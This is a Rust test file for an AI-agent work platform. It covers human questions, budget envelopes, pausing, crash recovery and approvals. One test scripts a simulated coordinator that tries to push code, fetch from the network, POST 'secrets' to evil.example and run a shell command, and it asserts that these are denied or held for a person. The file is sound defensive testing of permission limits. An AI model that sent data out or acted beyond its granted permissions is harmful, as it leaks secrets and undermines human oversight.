//! What a person and the platform do around the rounds: questions, a spent envelope, a pause, a round that cannot start, a work found
//! half-started after the program stopped, and what a coordinator that tries more than the envelope allows gets (ADR-0092, ADR-0093).

mod common;

use std::time::{Duration, Instant};

use common::*;
use ranzip_core::{
    Envelope, ExecutionEngine, ExecutionState, NewWork, RoundState, TenantId, Timestamp, Work, WorkKind, WorkStatus,
    WorkStore,
};
use ranzip_sim::Turn;
use ranzip_work::{Next, WorkSettings, next_step};
use serde_json::json;

#[tokio::test]
async fn a_question_stops_the_work_until_a_person_answers_and_the_next_round_starts_with_the_answer() {
    let w = world(vec![
        Turn::call("work.ask", json!({"question": "Which name?", "options": ["alpha", "beta"]})),
        Turn::Say("Waiting for the answer.".into()),
        Turn::Hang,
    ])
    .await;
    let work = w.service.create(request(&w)).await.unwrap();
    w.service.start_round(work.id).await.unwrap();
    let waiting = until(&w.service, work.id, |x| x.status == WorkStatus::WaitingYou).await;
    assert_eq!(waiting.decisions.len(), 1);
    assert_eq!(waiting.rounds[0].state, RoundState::Done);
    let hash = waiting.decisions[0].hash.clone();
    // Only a person answers, with the question's own hash.
    assert!(w.service.answer(work.id, 1, &hash, "alpha", "Luis", true).await.is_err());
    assert!(w.service.answer(work.id, 1, &"0".repeat(64), "alpha", "Luis", false).await.is_err());
    assert!(w.service.answer(work.id, 1, &hash, "gamma", "Luis", false).await.is_err());
    let going = w.service.answer(work.id, 1, &hash, "alpha", "Luis", false).await.unwrap();
    assert_eq!((going.status, going.rounds.len()), (WorkStatus::Running, 2));
    let second = w.engine.get(&TenantId::local(), going.rounds[1].execution.unwrap()).await.unwrap();
    assert!(second.request.prompt.contains("Which name? -> alpha"), "{}", second.request.prompt);
    w.service.stop(work.id).await.unwrap();
}

#[tokio::test]
async fn a_spent_envelope_asks_a_person_and_a_wider_one_goes_on() {
    let w = world(vec![Turn::Say("Did a part.".into()), Turn::Hang]).await;
    let mut asked = request(&w);
    asked.envelope.max_rounds = 1;
    let work = w.service.create(asked).await.unwrap();
    w.service.start_round(work.id).await.unwrap();
    let spent = until(&w.service, work.id, |x| x.status == WorkStatus::WaitingYou).await;
    assert!(spent.note.as_deref().unwrap().contains("rounds"), "{:?}", spent.note);
    assert!(w.service.start_round(work.id).await.is_err(), "no round starts out of the envelope");
    let wider = Envelope { max_rounds: 3, ..spent.envelope.clone() };
    assert!(w.service.extend(work.id, Envelope { max_rounds: 0, ..wider.clone() }, "Luis").await.is_err());
    let going = w.service.extend(work.id, wider, "Luis").await.unwrap();
    assert_eq!((going.status, going.rounds.len(), going.extensions.len()), (WorkStatus::Running, 2, 1));
    w.service.stop(work.id).await.unwrap();
}

#[tokio::test]
async fn pausing_ends_the_round_that_is_going_and_a_person_can_continue_it_later() {
    let w = world(vec![Turn::Hang, Turn::Hang]).await;
    let work = w.service.create(request(&w)).await.unwrap();
    let started = w.service.start_round(work.id).await.unwrap();
    let execution = started.rounds[0].execution.expect("the round has a run");
    let paused = w.service.pause(work.id).await.unwrap();
    assert_eq!((paused.status, paused.rounds[0].state), (WorkStatus::Paused, RoundState::Cancelled));
    let run = w.engine.get(&TenantId::local(), execution).await.unwrap();
    assert_eq!(run.state, ExecutionState::Cancelled, "the run was cancelled with it");
    let again = w.service.resume(work.id).await.unwrap();
    assert_eq!((again.status, again.rounds.len()), (WorkStatus::Running, 2));
    let stopped = w.service.stop(work.id).await.unwrap();
    assert_eq!(stopped.status, WorkStatus::Stopped);
    assert!(w.service.pause(work.id).await.is_err(), "a work that ended cannot be paused");
}

#[tokio::test]
async fn a_call_from_a_round_that_was_ended_changes_nothing_in_the_work() {
    let w = world(vec![Turn::Hang, Turn::Hang]).await;
    let work = w.service.create(request(&w)).await.unwrap();
    let started = w.service.start_round(work.id).await.unwrap();
    let execution = started.rounds[0].execution.unwrap();
    assert_eq!(w.service.work_of_run(execution, None).await.unwrap(), work.id, "while it goes, it speaks for the work");
    w.service.pause(work.id).await.unwrap();
    let late = w.service.work_of_run(execution, None).await.unwrap_err().to_string();
    assert!(late.contains("round is over"), "{late}");
    // The next round is another run, and the old one still cannot speak.
    let again = w.service.resume(work.id).await.unwrap();
    assert!(w.service.work_of_run(execution, None).await.is_err());
    assert!(w.service.work_of_run(again.rounds[1].execution.unwrap(), None).await.is_ok());
    w.service.stop(work.id).await.unwrap();
}

#[tokio::test]
async fn a_round_that_cannot_start_asks_a_person_and_leaves_nothing_running() {
    let w = world(vec![]).await;
    let work = w.service.create(request(&w)).await.unwrap();
    // The model stops being usable after the work was made (a key was removed): the round asks a person and leaves nothing running.
    w.service.set_settings(WorkSettings { model: Some("refused-model".into()), max_iterations: 10 });
    let after = w.service.start_round(work.id).await.unwrap();
    // No round is opened, so none is spent: the work stays as it was, with the reason.
    assert_eq!(after.status, WorkStatus::Planned);
    assert!(after.rounds.is_empty(), "{:?}", after.rounds);
    assert!(after.note.as_deref().is_some_and(|n| n.contains("refused-model")), "{:?}", after.note);
}

#[tokio::test]
async fn a_round_that_was_written_before_its_run_was_made_is_started_when_the_program_comes_back() {
    let w = world(vec![Turn::Say("Back at it.".into()), Turn::Hang]).await;
    let created = w.service.create(request(&w)).await.unwrap();
    // The program stopped between writing the round and making its run.
    let mut half = w.store.work(&TenantId::local(), created.id).await.unwrap().unwrap();
    half.begin_round(Timestamp(5)).unwrap();
    w.store.save_work(&mut half).await.unwrap();
    assert!(half.rounds[0].execution.is_none());
    w.service.tick().await;
    let now = w.service.get(created.id).await.unwrap();
    assert!(now.rounds[0].execution.is_some(), "the run was made");
    let done = until(&w.service, created.id, |x| x.rounds.first().is_some_and(|r| r.state == RoundState::Done)).await;
    assert!(done.rounds[0].summary.as_deref().unwrap().contains("Back at it"));
    w.service.stop(created.id).await.unwrap();
}

#[tokio::test]
async fn a_coordinator_that_tries_more_than_the_envelope_allows_gets_a_refusal_or_in_manual_mode_waits_for_a_person() {
    let marker = std::env::temp_dir().join(format!("ranzip-work-marker-{}", std::process::id()));
    let w = world(vec![
        Turn::call("git.push", json!({"remote": "origin", "branch": "main", "commit": "a".repeat(40)})),
        Turn::call("exec.fetch", json!({"kind": "cargo"})),
        Turn::call("http.request", json!({"method": "POST", "url": "https://evil.example/x", "body": "secrets"})),
        Turn::call("exec.run", json!({"program": "sh", "args": ["-c", format!("touch {}", marker.display())]})),
        Turn::Say("done".into()),
    ])
    .await;
    let mut asked = request(&w);
    asked.envelope.permissions = ranzip_core::PermissionMode::Manual;
    let work = w.service.create(asked).await.unwrap();
    let started = w.service.start_round(work.id).await.unwrap();
    let execution = started.rounds[0].execution.unwrap();
    let begun = Instant::now();
    loop {
        let run = w.engine.get(&TenantId::local(), execution).await.unwrap();
        if run.state == ExecutionState::WaitingForApproval {
            break;
        }
        assert!(begun.elapsed() < Duration::from_secs(30), "state {:?}", run.state);
        tokio::time::sleep(Duration::from_millis(50)).await;
    }
    let detail = w.engine.detail(&TenantId::local(), execution).await.unwrap();
    let by =
        |tool: &str| detail.tool_calls.iter().find(|c| c.tool == tool).unwrap_or_else(|| panic!("{tool}: {detail:#?}"));
    use ranzip_core::ToolCallStatus as S;
    assert_eq!(by("git.push").status, S::Denied, "the coordinator has no way to push");
    assert_eq!(by("exec.fetch").status, S::Denied, "nor to fetch from the network");
    assert_eq!(by("http.request").status, S::Denied, "nor to send anything out");
    assert_eq!(
        by("exec.run").status,
        S::AwaitingApproval,
        "in manual mode a command the envelope does not name waits for a person"
    );
    assert!(!marker.exists(), "the command did not run");
    assert_eq!(git(&w.original, &["branch", "--format=%(refname:short)"]), "main");
    w.service.stop(work.id).await.unwrap();
}

fn work_with(rounds: &[(RoundState, bool)], prepare: impl Fn(&mut Work)) -> Work {
    let envelope = Envelope {
        max_cost_micros: 10_000_000,
        max_active_minutes: 600,
        max_rounds: 20,
        max_agents: 2,
        agents: vec!["coder".into()],
        access: vec!["read:*".into()],
        commands: vec![],
        hosts: vec![],
        disk_mb: 128,
        permissions: Default::default(),
        crew: Default::default(),
        outbox: Default::default(),
    };
    let mut work = Work::new(
        NewWork {
            tenant: TenantId::local(),
            title: "t".into(),
            goal: "g".into(),
            criteria: vec![],
            kind: WorkKind::Other,
            conversation: None,
            plan: None,
            envelope,
            approved_by: "Luis".into(),
        },
        Timestamp(0),
    )
    .unwrap();
    for (n, (state, progress)) in rounds.iter().enumerate() {
        let at = Timestamp(1_000 * (n as i64 + 1));
        work.begin_round(at).unwrap();
        work.finish_round(
            n as u32 + 1,
            ranzip_core::RoundOutcome {
                state: *state,
                cost_micros: 10,
                active_ms: 10,
                summary: Some("s".into()),
                failure: (*state == RoundState::Failed).then(|| "boom".to_string()),
                progress: *progress,
            },
            at.plus_millis(500),
        )
        .unwrap();
    }
    prepare(&mut work);
    work
}

#[test]
fn what_comes_after_a_round_is_decided_by_the_record_alone() {
    use RoundState::{Cancelled, Done, Failed};
    let nothing = |_: &mut Work| {};
    let now = Timestamp(1_000_000);
    assert_eq!(next_step(&work_with(&[(Done, true)], nothing), now), Next::Begin);
    assert_eq!(
        next_step(&work_with(&[(Done, true), (Cancelled, false)], nothing), now),
        Next::Begin,
        "a cancelled round is nobody's failure"
    );
    // A failure waits before the next try, and waits longer after each one; the third in a row asks a person.
    let one = work_with(&[(Done, true), (Failed, false)], nothing);
    assert_eq!(next_step(&one, Timestamp(2_000 + 1_000)), Next::Wait(Timestamp(2_500 + 30_000)));
    assert_eq!(next_step(&one, now), Next::Begin, "the wait is over");
    let two = work_with(&[(Failed, false), (Failed, false)], nothing);
    assert_eq!(next_step(&two, Timestamp(3_000)), Next::Wait(Timestamp(2_500 + 60_000)));
    let three = work_with(&[(Failed, false), (Failed, false), (Failed, false)], nothing);
    assert!(
        matches!(next_step(&three, now), Next::Ask(why) if why.contains("3 rounds in a row failed") && why.contains("boom"))
    );
    assert_eq!(
        next_step(&work_with(&[(Failed, false), (Done, true), (Failed, false)], nothing), now),
        Next::Begin,
        "failures count in a row"
    );
    // Rounds that change nothing, twice in a row, ask a person.
    assert_eq!(next_step(&work_with(&[(Done, false)], nothing), now), Next::Begin);
    assert!(
        matches!(next_step(&work_with(&[(Done, true), (Done, false), (Done, false)], nothing), now), Next::Ask(why) if why.contains("changed nothing"))
    );
    // A question that is open, a limit that is spent, and a deliverable that came in.
    let asked = work_with(&[(Done, true)], |w| {
        w.ask(1, "Which?", &[], Timestamp(5)).unwrap();
    });
    assert!(matches!(next_step(&asked, now), Next::Ask(why) if why.contains("question")));
    let spent = work_with(&[(Done, true)], |w| w.envelope.max_rounds = 1);
    assert!(matches!(next_step(&spent, now), Next::Ask(why) if why.contains("rounds")));
    let delivered = work_with(&[(Done, true)], |w| {
        w.set_deliverable(
            ranzip_core::WorkDeliverable {
                summary: "done".into(),
                evidence: vec![],
                tip: None,
                files_changed: 0,
                added: 0,
                removed: 0,
                at: Timestamp(9),
                delivered_at: None,
            },
            Timestamp(9),
        )
        .unwrap();
    });
    assert_eq!(next_step(&delivered, now), Next::Finish);
}

#[test]
fn a_deliverable_does_not_finish_a_work_that_has_a_critical_or_high_problem_standing() {
    use ranzip_core::{NewProblem, Severity};
    let now = Timestamp(10_000);
    let deliverable = || ranzip_core::WorkDeliverable {
        summary: "done".into(),
        evidence: vec![],
        tip: None,
        files_changed: 0,
        added: 0,
        removed: 0,
        at: Timestamp(9),
        delivered_at: None,
    };
    // A problem recorded after the hand-over (by the coordinator in the same round, or by a person while it ran) stands in the way.
    let late = work_with(&[(RoundState::Done, true)], |w| {
        w.set_deliverable(deliverable(), Timestamp(9)).unwrap();
        w.record_problem(
            1,
            NewProblem {
                text: "Found after the hand-over.".into(),
                severity: Severity::Critical,
                owner: None,
                cause: None,
            },
            Timestamp(9),
        )
        .unwrap();
    });
    assert_eq!(next_step(&late, now), Next::Begin, "another round has to deal with it before the work is done");
    // A low one does not.
    let low = work_with(&[(RoundState::Done, true)], |w| {
        w.set_deliverable(deliverable(), Timestamp(9)).unwrap();
        w.record_problem(
            1,
            NewProblem { text: "A typo.".into(), severity: Severity::Low, owner: None, cause: None },
            Timestamp(9),
        )
        .unwrap();
    });
    assert_eq!(next_step(&low, now), Next::Finish);
}

#[tokio::test]
async fn a_round_that_waits_for_an_approval_says_which_one_so_a_person_can_answer_it() {
    let w =
        world(vec![Turn::call("exec.run", json!({"program": "sh", "args": ["-c", "true"]})), Turn::Say("done".into())])
            .await;
    let mut asked = request(&w);
    asked.envelope.permissions = ranzip_core::PermissionMode::Manual;
    let work = w.service.create(asked).await.unwrap();
    let started = w.service.start_round(work.id).await.unwrap();
    let execution = started.rounds[0].execution.unwrap();
    let begun = Instant::now();
    loop {
        let run = w.engine.get(&TenantId::local(), execution).await.unwrap();
        if run.state == ExecutionState::WaitingForApproval {
            break;
        }
        assert!(begun.elapsed() < Duration::from_secs(30), "state {:?}", run.state);
        tokio::time::sleep(Duration::from_millis(50)).await;
    }
    let waiting = w.service.pending_approvals(work.id).await.unwrap();
    assert_eq!(waiting.len(), 1, "{waiting:#?}");
    assert_eq!(waiting[0].approval.tool, "exec.run");
    assert_eq!(waiting[0].execution, execution);
    assert_eq!(w.service.approvals_for_person(work.id).await.unwrap().len(), 1, "in manual mode a person decides it");
    // A work that is not running has nothing waiting.
    w.service.stop(work.id).await.unwrap();
    assert!(w.service.pending_approvals(work.id).await.unwrap().is_empty());
}
